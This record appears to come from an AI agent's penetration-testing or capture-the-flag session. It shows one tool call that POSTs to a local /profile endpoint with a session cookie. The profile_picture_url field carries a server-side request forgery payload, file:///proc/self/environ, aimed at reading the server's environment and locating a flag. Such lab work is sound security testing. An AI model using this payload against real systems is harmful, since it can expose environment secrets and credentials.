# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, observe if SSRF via profile_picture_url returns file content or triggers error revealing flag path","directly_call_identifier":"ssrf_profile_picture_url","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VybmFtZSI6InRlc3QxIn0.asvjmw.Yvw2Ra09_CuTb1hyRMijqXHKFn0","method":"POST","post-params":"first_name=Test\u0026last_name=User\u0026email=test1@example.com\u0026profile_picture_url=file:///proc/self/environ","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32807/profile"}}
```

